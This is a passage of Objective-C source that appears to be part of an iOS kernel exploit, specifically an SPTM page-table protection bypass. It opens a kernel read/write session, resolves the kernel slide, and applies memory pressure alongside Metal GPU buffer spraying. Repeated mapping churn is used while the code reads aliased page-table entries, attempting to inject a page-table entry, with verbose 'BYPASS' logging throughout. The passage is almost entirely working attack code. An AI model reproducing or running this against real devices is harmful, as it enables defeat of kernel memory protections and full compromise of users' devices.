                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT PRESS2 mmap stop chunks=%d host_free=%u host_comp=%u msLevel=%d errno=%d",
                    env.chunkCount, freeCount, comp, msLevel, errno]);
                break;
            }
            int ci = env.chunkCount;
            chunks[ci] = chunk;
            env.chunkCount++;
            UPTTouchChunk(chunk, pSize / pageSize, pageSize, ci);
            ++pressureIter;
            if ((pressureIter % 4) == 0) {
                UPTVmStats(&freeCount, &comp);
                UPTQuerySysMem(&sysFree, &msLevel, &vmPress);
                int iopl = 0, kw = 0, compS = 0, freeS = 0, active = 0;
                int inactive = 0, pageout = 0, other = 0;
                int sb = -1, sp = -1, sqs = -1;
                uint64_t spa = 0;
                UPTSampleTrackedState(&env, "PRESS", pressureIter, 16,
                                      &iopl, &kw, &compS, &freeS, &active,
                                      &inactive, &pageout, &other, &sb, &sp,
                                      &sqs, &spa);
                if ((pressureIter % 16) == 0) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT PRESS2 iter=%d chunks=%d host_free=%u host_comp=%u msLevel=%d iopl=%d kw=%d comp=%d freeQ=%d active=%d inactive=%d pageout=%d other=%d",
                        pressureIter, env.chunkCount, freeCount, comp,
                        msLevel, iopl, kw, compS, freeS, active, inactive,
                        pageout, other]);
                }
                if (freeS > 0 || pageout > 0) {
                    pressureTriggered = YES;
                    pressureSampled = YES;
                    why = "sample";
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT SAMPLE_TRIGGER iter=%d chunks=%d host_free=%u host_comp=%u msLevel=%d iopl=%d kw=%d comp=%d freeQ=%d active=%d inactive=%d pageout=%d other=%d",
                        pressureIter, env.chunkCount, freeCount, comp,
                        msLevel, iopl, kw, compS, freeS, active, inactive,
                        pageout, other]);
                    break;
                }
            }
        }
        if (abortAll) break;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT PRESS2_END why=%s triggered=%d iter=%d chunks=%d host_free=%u host_comp=%u msLevel=%d",
            why, pressureTriggered ? 1 : 0, pressureIter, env.chunkCount,
            freeCount, comp, msLevel]);

        int roundCycles = 0;
        while (roundCycles < 16 && !env.userProof && !env.pteInjected &&
               churnCycles < maxLeafCycles && NowNs() < experimentDeadlineNs) {
            if (!env.churnBase || !env.churnSize) {
                if (!UPTReserveChurn(&env, &churnRaw, &churnMapSize)) {
                    BypassLog(@"BYPASS UPT CHURN_REMAP failed");
                    abortAll = YES;
                    break;
                }
            }
            ++churnCycles;
            ++roundCycles;
            int hb = -1, hk = -1;
            int rc = UPTLeafCycle(&env, churnCycles, 32, 200000U, &hb, &hk);
            if (rc == UPT_CYCLE_HIT) {
                UPTVmStats(&freeCount, &comp);
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT LEAFCYCLE cycle=%d round=%d blocks=%llu free=%u comp=%u rc=%d hitBuf=%d hitPage=%d gpuData=%d",
                    churnCycles, roundCycles,
                    (unsigned long long)env.churnFaultedBlocks,
                    freeCount, comp, rc, hb, hk, env.gpuDataLandings]);
                if (UPTHandleHit(&env, hb, hk)) break;
                BypassLog(@"BYPASS UPT HIT_UNVERIFIED");
            } else if (rc == UPT_CYCLE_ERROR) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT LEAFCYCLE_ERR cycle=%d", churnCycles]);
                abortAll = YES;
                break;
            }
            if (env.pteInjected || env.userProof) break;
            if ((pressureSampled || churnCycles <= 16) && roundCycles == 1 &&
                env.churnBase && env.churnSize) {
                uint64_t fs = env.churnFaultedBlocks * (32ULL << 20);
                if (fs > env.churnSize) fs = env.churnSize;
                BOOL lf = UPTCheckMappingLeafTables(&env, env.churnBase, fs,
                                                    "CYC");
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT CYC_LEAFCHECK cycle=%d found=%d injected=%d",
                    churnCycles, lf ? 1 : 0,
                    env.pteInjected ? 1 : 0]);
                if (env.pteInjected || env.userProof) break;
            }
            if (roundCycles == 16) {
                int leafN = 0, chunkN = 0, canN = 0, otherN = 0;
                uint64_t rawOthers[4] = {0, 0, 0, 0};
                int rawOtherN = 0;
                for (int idx = 0; idx < env.nbuf * UPT_NPAGES; idx += 16) {
                    int b = idx / UPT_NPAGES;
                    int k = idx % UPT_NPAGES;
                    UPTBuf *bb = &env.bufs[b];
                    if (!bb->havePT[k] || !bb->managed[k]) continue;
                    uint64_t aw = 0;
                    if (!KReadU64(bb->alias[k], &aw)) continue;
                    if (UPTLooksLikeLeafPte(aw)) ++leafN;
                    else if (((aw >> 60) & 0xfULL) == 0xDULL) ++chunkN;
                    else if (aw == bb->canary[k]) ++canN;
                    else {
                        ++otherN;
                        if (rawOtherN < 4)
                            rawOthers[rawOtherN++] = aw;
                    }
                }
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT ALIAS_SAMPLE cycle=%d leaf=%d chunkData=%d canary=%d other=%d raw0=0x%llx raw1=0x%llx raw2=0x%llx raw3=0x%llx",
                    churnCycles, leafN, chunkN, canN, otherN,
                    rawOthers[0], rawOthers[1], rawOthers[2], rawOthers[3]]);
            }
            if (churnRaw) {
                munmap(churnRaw, churnMapSize);
                churnRaw = NULL;
            }
            env.churnBase = 0;
            env.churnSize = 0;
            env.churnFaultedBlocks = 0;
        }
        UPTVmStats(&freeCount, &comp);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT CHURN_ROUND cycles=%d totalCycles=%d chunks=%d free=%u comp=%u",
            roundCycles, churnCycles, env.chunkCount, freeCount, comp]);
    }
    if (sprayReady && env.sprayPSO && !env.pteInjected && !env.userProof) {
        UPTCountLeafLandings(&env, "FINAL");
    }

    UPTStopPressureChild(0);
    UPTStopPressureChild(1);
    LogVMStats("UPT_END");
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT DONE chunks=%d cycles=%d data=%d chunkData=%d gpuData=%d pt=%d ptBuf=%d ptPage=%d ptVA=0x%llx ptWriteLanded=%d postHoc=%d injected=%d userProof=%d injectVA=0x%llx markerPA=0x%llx dealloc=%d",
        env.chunkCount, churnCycles, env.dataLandings, env.chunkLandings,
        env.gpuDataLandings,
        env.ptLanded ? 1 : 0, env.ptBuf, env.ptPage, env.ptVA,
        env.ptWriteLanded ? 1 : 0, env.postHocLanded ? 1 : 0,
        env.pteInjected ? 1 : 0, env.userProof ? 1 : 0, env.injectVA,
        env.markerPA, gUPTDealloc]);
}

BOOL sptm_bypass_run(krw_log_block_t logger) {
    gBypassLogger = logger;
    gKeepAliveBuffers = [NSMutableArray array];
    BypassLog(@"BYPASS BEGIN");

    KRWInfo info = krw_info();
    gSlide = info.kernelSlide;

    BOOL sessionOpen = NO;
    @try {
        int sessionStatus = krw_kread_bulk_session_begin();
        if (sessionStatus == KRWStatusOK) {
            sessionOpen = YES;
            gBulkSessionOpen = YES;
            BypassLog(@"BYPASS KRW SESSION open route=ack-cache");
            LogHostStatsSlot1("SESSION_OPEN");
            if (!RepairHostStatsSlot1("SESSION_OPEN")) {
                BypassLog(@"BYPASS HSTATS SESSION_OPEN repair_failed=1");
            }
        } else {
            BypassLog([NSString stringWithFormat:
                @"BYPASS KRW SESSION begin failed status=%d error=%@",
                sessionStatus, krw_last_error()]);
        }
        (void)ResolveProcInfo();
        if (gBulkSessionOpen) {
            LogHostStatsSlot1("AFTER_PROC");
            if (!RepairHostStatsSlot1("AFTER_PROC")) {
                BypassLog(@"BYPASS HSTATS AFTER_PROC repair_failed=1");
            }
        }
        id<MTLDevice> device = MTLCreateSystemDefaultDevice();
        if (!device) {
            BypassLog(@"BYPASS FAIL no Metal device");
            return NO;
        }
        BypassLog([NSString stringWithFormat:
            @"BYPASS DEVICE name=%@ pageSize=%zu",
            device.name, (size_t)vm_page_size]);
        id<MTLCommandQueue> queue = [device newCommandQueue];
        if (!queue) {
            BypassLog(@"BYPASS FAIL no command queue");
            return NO;
        }

        RunUPTExperiment(device, queue);

        BypassLog(@"BYPASS TEST_DONE");
        return YES;
    } @catch (NSException *ex) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS EXCEPTION %@", ex.reason]);
        return NO;
    } @finally {
        gBulkSessionOpen = NO;
        if (sessionOpen) {
            int endStatus = krw_kread_bulk_session_end();
            if (endStatus != KRWStatusOK) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS KRW SESSION end failed status=%d error=%@",
                    endStatus, krw_last_error()]);
            } else {
                BypassLog(@"BYPASS KRW SESSION end ok");
            }
        }
        gKeepAliveBuffers = nil;
    }
}
